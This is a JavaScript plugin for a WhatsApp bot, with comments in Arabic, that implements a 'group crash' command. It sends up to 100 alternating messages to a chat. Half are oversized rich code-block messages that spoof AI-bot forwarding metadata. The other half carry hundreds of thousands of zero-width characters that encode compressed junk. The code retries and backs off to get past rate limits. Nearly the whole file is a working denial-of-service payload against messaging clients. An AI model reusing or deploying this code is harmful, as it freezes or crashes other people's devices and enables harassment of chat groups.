import zlib from "zlib";
import { generateWAMessageFromContent } from "@whiskeysockets/baileys";

// =====================================================
// ✦ ZAINO SEISHIRO
// الحقوق محفوظة لـ ✧ 𝐙𝐀𝐈𝐍𝐎 𝐒𝐄𝐈𝐒𝐇𝐈𝐑𝐎 ✧
// =====================================================

const BOT_NAME = "✧ 𝐙𝐀𝐈𝐍𝐎 𝐒𝐄𝐈𝐒𝐇𝐈𝐑𝐎 ✧";
const DECORATED_ZAINO = "✦ 𓆩 𝐙𝐀𝐈𝐍𝐎 𝐒𝐄𝐈𝐒𝐇𝐈𝐑𝐎 𓆪 ✦";
const VISIBLE_WORD = "zaino bot";

const DEFAULT_REPEAT_COUNT = 100;
const MAX_REPEAT_COUNT = 100;

// إعدادات رسالة zaino bot العادية (تظهر ثانياً وتكون آخر رسالة في النهاية)
const SMALL_LINES = 1400;
const BASE_LARGE_LINES = 4800;
const RESET_LARGE_LINES = 3800;
const CYCLE_BOOST = 1100;
const STEP_LARGE_LINES = 1800;
const MAX_LINES = 120000;
const MAX_HIDDEN_CHARS = 320000;

// إعدادات الرسالة الكبيرة (تظهر أولاً)
const CODE_BLOCKS_PER_MSG = 14;
const LINES_PER_CODE_BLOCK = 260;

// إعدادات الإرسال والتحمل
const DELAY_MS = 180;
const RATE_LIMIT_WAIT_MS = 2000;
const MAX_SEND_RETRIES = 6;

// نمط التتابع: صغير -> 3 صغار متتالية -> كبير
const PATTERN_SEQUENCE = [
    "SMALL",
    "SMALL",
    "SMALL",
    "SMALL",
    "LARGE"
];

const CHUNKS = [
    "function fn_%R%(a, b) { return a + b * %N%; }\n",
    "const c_%R% = (x) => ((x ^ %N%) * %M%) >>> 0;\n",
    "let arr_%R% = [%N%, %M%, %K%, %N%];\n",
    "class Cls_%R% { constructor() { this.v = %N%; } }\n",
    "def py_%R%(a, b):\n    return (a * %N%) + b\n",
    "for (let i = 0; i < %S%; i++) { acc_%R% += i; }\n",
    "public int jv_%R%(int x) { return x + %N%; }\n",
    "fn rs_%R%(n: i32) -> i32 { n.wrapping_add(%N%) }\n",
    "func go_%R%(a int) int { return a + %N% }\n",
    "$php_%R% = fn($x) => $x * %N%;\n"
];

const SNIPPETS = [
    "function zaino_fn_%R%(a, b) { return (a * %N%) + (b ^ %M%); }\n",
    "const zaino_map_%R% = new Map([[%N%, %M%], [%K%, %S%]]);\n",
    "async function zaino_job_%R%(x) { return Promise.resolve((x + %N%) * %K%); }\n",
    "class ZainoNode_%R% { constructor() { this.id = %N%; this.val = %M%; } }\n",
    "for (let i = 0; i < %S%; i++) { zaino_acc_%R% += (i * %N%) % 97; }\n",
    "const zaino_buf_%R% = Buffer.alloc(%S%, %K%).toString('hex');\n",
    "def zaino_py_%R%(x, y=%N%):\n    return (x * y) + %M%\n",
    "fn zaino_rs_%R%(n: u64) -> u64 { n.wrapping_mul(%N%).wrapping_add(%M%) }\n"
];

function getJid(m) {
    return m?.key?.remoteJid || m?.chat || m?.from;
}

function getBody(m) {
    const msg = m?.message || {};
    return (
        msg.conversation ||
        msg.extendedTextMessage?.text ||
        msg.imageMessage?.caption ||
        msg.videoMessage?.caption ||
        m?.body ||
        m?.text ||
        ""
    ).trim();
}

function getArgs(m, text, args) {
    if (Array.isArray(args) && args.length > 0) {
        return args.join(" ").trim();
    }
    if (typeof text === "string" && text.trim()) {
        return text.trim();
    }
    return getBody(m).replace(/^\S+\s*/, "").trim();
}

// يقبل أرقاماً فقط؛ لو مفيش رقم أو في حروف يرجع 100
function parseStrictRepeatCount(rawArgs) {
    const cleaned = String(rawArgs || "").trim();
    if (!/^\d+$/.test(cleaned)) {
        return DEFAULT_REPEAT_COUNT;
    }
    const num = parseInt(cleaned, 10);
    if (!Number.isFinite(num) || num <= 0) {
        return DEFAULT_REPEAT_COUNT;
    }
    return Math.min(num, MAX_REPEAT_COUNT);
}

function sleep(ms) {
    return new Promise((resolve) => setTimeout(resolve, ms));
}

function isRateLimitError(err) {
    const msg = String(err?.message || err || "").toLowerCase();
    return (
        msg.includes("rate-overlimit") ||
        msg.includes("rate limit") ||
        msg.includes("overlimit") ||
        msg.includes("429") ||
        msg.includes("xml-not-well-formed") ||
        msg.includes("bad mac") ||
        msg.includes("connection closed") ||
        msg.includes("timed out")
    );
}

async function sendText(sock, jid, text, quoted) {
    try {
        return await sock.sendMessage(
            jid,
            { text },
            quoted ? { quoted } : {}
        );
    } catch (err) {
        console.error("[كراش-جروب][sendText]", err?.message || err);
        return null;
    }
}

function createUniqueMessageId(sock, botJid) {
    if (typeof sock.generateMessageIDV2 === "function") {
        return sock.generateMessageIDV2(botJid);
    }
    const rand = Math.random().toString(36).slice(2, 8).toUpperCase();
    return `ZAINO-${Date.now().toString(36).toUpperCase()}-${rand}`;
}

async function sendRich(sock, jid, richMessage) {
    const userId = sock.user?.id || sock.user?.jid;

    const botJid = userId
        ? (
            userId.includes(":")
                ? userId.split(":")[0] + "@s.whatsapp.net"
                : userId
        )
        : undefined;

    const contextInfo = {
        isForwarded: true,
        forwardingScore: 999,
        forwardedAiBotMessageInfo: {
            botJid: "867051314767696@bot"
        },
        forwardOrigin: 4
    };

    const message = await generateWAMessageFromContent(
        jid,
        {
            botForwardedMessage: {
                message: {
                    richResponseMessage: {
                        ...richMessage,
                        contextInfo
                    }
                }
            }
        },
        {
            ...(botJid
                ? {
                    userJid: botJid,
                    senderId: botJid
                }
                : {}),
            messageId: createUniqueMessageId(sock, botJid)
        }
    );

    return sock.relayMessage(
        jid,
        message.message,
        {
            messageId: message.key.id
        }
    );
}

// -----------------------------------------------------
// رسالة zaino bot العادية (تظهر ثانياً وتكون آخر رسالة في النهاية)
// -----------------------------------------------------

function buildFastRandomCode(targetLines) {
    const safeLines = Math.max(100, Math.min(Number(targetLines) || SMALL_LINES, MAX_LINES));
    const lines = new Array(safeLines);
    const chunkLen = CHUNKS.length;
    const seed = (((Math.random() * 1000000000) | 0) ^ (Date.now() & 0xffffffff)) >>> 0;

    for (let i = 0; i < safeLines; i++) {
        const base = CHUNKS[i % chunkLen];
        const r = ((i * 73856093) ^ seed ^ ((i * 19349663) & 0xffff)) >>> 0;
        const n = ((r % 9999) + i) % 9999;
        const m = r % 999;
        const k = r % 99;
        const s = 10 + (r % 90);

        lines[i] = base
            .replace("%R%", r.toString(36))
            .replace("%N%", String(n))
            .replace("%M%", String(m))
            .replace("%K%", String(k))
            .replace("%S%", String(s));
    }

    return lines.join("");
}

const ZW = ["\u200B", "\u200C", "\u200D", "\uFEFF"];

function bufferToZeroWidth(buffer) {
    const out = new Array(buffer.length * 4);
    let idx = 0;

    for (let i = 0; i < buffer.length; i++) {
        const byte = buffer[i];
        out[idx++] = ZW[(byte >> 6) & 3];
        out[idx++] = ZW[(byte >> 4) & 3];
        out[idx++] = ZW[(byte >> 2) & 3];
        out[idx++] = ZW[byte & 3];
    }

    return out.join("");
}

function buildClearMessage(visible, hiddenZeroWidth) {
    return `${visible}\n${hiddenZeroWidth}`;
}

function buildSafeHiddenMessage(linesCount) {
    let currentLines = Math.min(Math.max(100, linesCount), MAX_LINES);
    let rawCode = buildFastRandomCode(currentLines);
    let compressed = zlib.gzipSync(Buffer.from(rawCode, "utf8"), { level: 1 });
    let hidden = bufferToZeroWidth(compressed);

    while (hidden.length > MAX_HIDDEN_CHARS && currentLines > 200) {
        currentLines = Math.floor(currentLines * 0.72);
        rawCode = buildFastRandomCode(currentLines);
        compressed = zlib.gzipSync(Buffer.from(rawCode, "utf8"), { level: 1 });
        hidden = bufferToZeroWidth(compressed);
    }

    const hitCeiling = hidden.length >= MAX_HIDDEN_CHARS * 0.9;
    const finalMessage = buildClearMessage(VISIBLE_WORD, hidden);

    return {
        finalMessage,
        usedLines: currentLines,
        hitCeiling
    };
}

// -----------------------------------------------------
// الرسالة الكبيرة (تظهر أولاً)
// -----------------------------------------------------

function buildTallDecoratedHeader(stepIndex, totalCount) {
    const zainoStack = Array.from({ length: 16 }, (_, idx) =>
        `│ ${DECORATED_ZAINO}  •  zaino bot #${idx + 1}  •  ${BOT_NAME}`
    ).join("\n");

    const wideRow =
        "zaino bot  ✦  zaino bot  ✦  zaino bot  ✦  zaino bot  ✦  zaino bot";

    return (
        "╭━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━⬣\n" +
        `│       ✦ ${BOT_NAME} ✦\n` +
        `│       ${DECORATED_ZAINO}\n` +
        `│       📦 دفعة: ${stepIndex + 1} / ${totalCount}\n` +
        "╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━⬣\n\n" +
        "┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n" +
        zainoStack + "\n" +
        `┃ ${wideRow}\n` +
        `┃ ${wideRow}\n` +
        "┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    );
}

function buildCodeBlockChunk(blockIdx, seed) {
    const lines = new Array(LINES_PER_CODE_BLOCK);
    const len = SNIPPETS.length;

    lines[0] =
        `// === zaino bot [BLOCK ${blockIdx + 1}] :: ${BOT_NAME} ===\n`;

    for (let i = 1; i < LINES_PER_CODE_BLOCK; i++) {
        const tpl = SNIPPETS[(i + blockIdx) % len];
        const r = ((i * 73856093) ^ seed ^ (blockIdx * 19349663) ^ Date.now()) >>> 0;
        const n = ((r % 9999) + i) % 9999;
        const m = r % 999;
        const k = r % 99;
        const s = 10 + (r % 90);

        lines[i] = tpl
            .replace("%R%", r.toString(36))
            .replace("%N%", String(n))
            .replace("%M%", String(m))
            .replace("%K%", String(k))
            .replace("%S%", String(s));
    }

    return lines.join("");
}

function buildRichCrashPayload(stepIndex, totalCount) {
    const seed = (((Math.random() * 1000000000) | 0) ^ (Date.now() & 0xffffffff)) >>> 0;
    const codeBlocks = [];

    for (let b = 0; b < CODE_BLOCKS_PER_MSG; b++) {
        codeBlocks.push({
            highlightType: 1,
            codeContent: buildCodeBlockChunk(b, seed)
        });
    }

    return {
        messageType: 1,
        submessages: [
            {
                messageType: 2,
                messageText: buildTallDecoratedHeader(stepIndex, totalCount)
            },
            {
                messageType: 5,
                codeMetadata: {
                    codeLanguage: "javascript",
                    codeBlocks
                }
            }
        ]
    };
}

// -----------------------------------------------------
// إرسال مرن وسريع لكلتا الرسالتين
// -----------------------------------------------------

async function resilientSendZainoNormal(sock, jid, textMessage) {
    let waitMs = RATE_LIMIT_WAIT_MS;

    for (let attempt = 1; attempt <= MAX_SEND_RETRIES; attempt++) {
        try {
            await sendRich(sock, jid, {
                messageType: 1,
                submessages: [
                    {
                        messageType: 2,
                        messageText: textMessage
                    }
                ]
            });
            return true;
        } catch (richErr) {
            try {
                await sock.sendMessage(jid, {
                    text: textMessage
                });
                return true;
            } catch (err) {
                const errMsg = String(err?.message || richErr?.message || err || "");
                console.error(`[كراش-جروب][zaino bot][محاولة ${attempt}/${MAX_SEND_RETRIES}]`, errMsg);

                if (attempt === MAX_SEND_RETRIES) {
                    return false;
                }

                if (isRateLimitError(err) || isRateLimitError(richErr)) {
                    await sleep(waitMs);
                    waitMs = Math.min(waitMs * 1.5, 10000);
                } else {
                    await sleep(300 * attempt);
                }
            }
        }
    }

    return false;
}

async function resilientSendLarge(sock, jid, richMessage) {
    let waitMs = RATE_LIMIT_WAIT_MS;

    for (let attempt = 1; attempt <= MAX_SEND_RETRIES; attempt++) {
        try {
            await sendRich(sock, jid, richMessage);
            return true;
        } catch (err) {
            console.error(
                `[كراش-جروب][كبير][محاولة ${attempt}/${MAX_SEND_RETRIES}]`,
                err?.message || err
            );

            if (attempt === MAX_SEND_RETRIES) {
                return false;
            }

            if (isRateLimitError(err)) {
                await sleep(waitMs);
                waitMs = Math.min(waitMs * 1.5, 10000);
            } else {
                await sleep(300 * attempt);
            }
        }
    }

    return false;
}

async function handler(m, ctx = {}) {
    const sock = ctx.conn || ctx.sock || globalThis.conn;
    const jid = getJid(m);
    if (!sock || !jid) return;

    const rawArgs = getArgs(m, ctx.text, ctx.args);
    const repeatCount = parseStrictRepeatCount(rawArgs);
    const initialLargeLines = BASE_LARGE_LINES;

    await sendText(
        sock,
        jid,
        "╭━━━〔 ✦ " + BOT_NAME + " 〕━━━⬣\n" +
        `│ بدء الإرسال (الكبير أولاً ثم zaino bot) (${repeatCount} رسالة)\n` +
        `│ ${DECORATED_ZAINO}\n` +
        "╰━━━━━━━━━━━━━━━━━━⬣",
        m
    );

    let cycle = 0;
    let currentLargeLines = initialLargeLines;
    let sentCount = 0;
    let normalIndex = 0;
    let lastSentWasNormal = false;

    for (let i = 0; i < repeatCount; i++) {
        try {
            // الخطوات الزوجية (0, 2, 4...) ترسل الرسالة الكبيرة أولاً
            // والخطوات الفردية (1, 3, 5...) ترسل zaino bot العادية ثانياً
            if (i % 2 === 0) {
                const payload = buildRichCrashPayload(i, repeatCount);
                const ok = await resilientSendLarge(sock, jid, payload);
                if (ok) {
                    sentCount += 1;
                }
                lastSentWasNormal = false;
            } else {
                const mode = PATTERN_SEQUENCE[normalIndex % PATTERN_SEQUENCE.length];
                normalIndex += 1;

                const requestedLines = mode === "LARGE" ? currentLargeLines : SMALL_LINES;
                const built = buildSafeHiddenMessage(requestedLines);

                const delivered = await resilientSendZainoNormal(sock, jid, built.finalMessage);
                if (delivered) {
                    sentCount += 1;
                }
                lastSentWasNormal = true;

                if (mode === "LARGE") {
                    if (built.hitCeiling || built.usedLines >= MAX_LINES) {
                        cycle += 1;
                        currentLargeLines = Math.min(
                            RESET_LARGE_LINES + cycle * CYCLE_BOOST,
                            MAX_LINES
                        );
                    } else {
                        currentLargeLines = Math.min(
                            built.usedLines + STEP_LARGE_LINES,
                            MAX_LINES
                        );
                    }
                }
            }
        } catch (stepError) {
            console.error(`[كراش-جروب][خطوة ${i + 1}]`, stepError?.message || stepError);
            await sleep(400);
        }

        if (i < repeatCount - 1 && DELAY_MS > 0) {
            await sleep(DELAY_MS);
        }
    }

    // إذا انتهت الحلقة على رسالة كبيرة، نرسل رسالة zaino bot العادية لتكون هي آخر رسالة تظهر
    if (!lastSentWasNormal) {
        try {
            const mode = PATTERN_SEQUENCE[normalIndex % PATTERN_SEQUENCE.length];
            const requestedLines = mode === "LARGE" ? currentLargeLines : SMALL_LINES;
            const built = buildSafeHiddenMessage(requestedLines);
            const delivered = await resilientSendZainoNormal(sock, jid, built.finalMessage);
            if (delivered) {
                sentCount += 1;
            }
        } catch (tailErr) {
            console.error("[كراش-جروب][ختام zaino bot]", tailErr?.message || tailErr);
        }
    }

    await sendText(
        sock,
        jid,
        "╭━━━〔 ✅ " + BOT_NAME + " 〕━━━⬣\n" +
        `│ اكتمل الإرسال (${sentCount}/${repeatCount})\n` +
        `│ ${DECORATED_ZAINO}\n` +
        "╰━━━━━━━━━━━━━━━━━━⬣",
        m
    );
}

handler.help = ["كراش-الجروب <عدد>"];
handler.tags = ["general"];
handler.command = /^(كراش-الجروب|كراش|كراشش)$/i;

export default handler;
